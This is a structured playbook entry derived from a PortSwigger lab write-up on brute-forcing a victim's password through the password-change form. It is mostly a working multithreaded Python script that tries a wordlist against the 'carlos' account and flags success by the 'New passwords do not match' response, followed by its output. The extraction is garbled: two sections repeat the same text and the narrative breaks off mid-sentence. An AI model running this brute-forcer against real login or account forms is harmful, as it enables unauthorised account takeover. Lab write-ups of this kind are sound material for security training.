# Password brute-force via password change

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8FEE991E32FDB2C5`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/Authentication/Auth-12/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Authentication/Auth-12/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Password brute-force via password change! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Password brute-force via password change! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Password brute-force via password change and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation

## Tools

burpsuite, python

## Phases

### exploitation: Exploitation

Login page: Login as user wiener: In here, we can change user's password. Let's try to update our password and intercept the request via Burp Suite: When we clicked the Change password button, it'll send a POST request to /my-account/change-password, with parameter username, current-password, new-password-1, and new-password-2. Let's drop that request and test one thing. What if I entered an incorrect current password? If the current password is incorrect, it'll redirect me to /login. Also, the

```py
#!/usr/bin/env python3

import requests
from threading import Thread
from time import sleep

def fetchPassword(filename):
    listPassword = list()

    with open(filename) as fd:
        for line in fd:
            listPassword.append(line.strip())

    return listPassword

def sendRequest(url, cookie, password):
    loginData = {
        'username': 'carlos',
        'current-password': password,
        'new-password-1': 'fakepassword',
        'new-password-2': 'fakefakepassword'
    }

    loginRequestText = requests.post(url, cookies=cookie, data=loginData).text

    if 'New passwords do not match' in loginRequestText:
        print(f'[+] Found password: <REDACTED_SECRET>')

def main():
    url = 'https://0abf002404a8267cc24aa2710069002f.web-security-academy.net/my-account/change-password'
    cookie = {
        'session': 'vGQDEH6spu3GS37ZaaFrD05G1hdB1Vo1',
        'session': 'MTTOtDOjdJHZRfxAtEgbVh7LiiSnLcqJ'
    }

    passwordFileName = './auth_password.txt'
    listPassword = fetchPassword(passwordFileName)
    
    for password in listPassword:
        thread = Thread(target=sendRequest, args=(url, cookie, password))
        thread.start()
        sleep(0.2)

if __name__ == '__main__':
    main()
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Authentication]
└─# python3 enum_password_changepassword.py
[+] Found password: <REDACTED_SECRET>

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/Authentication/Auth-12/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Authentication/Auth-12/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
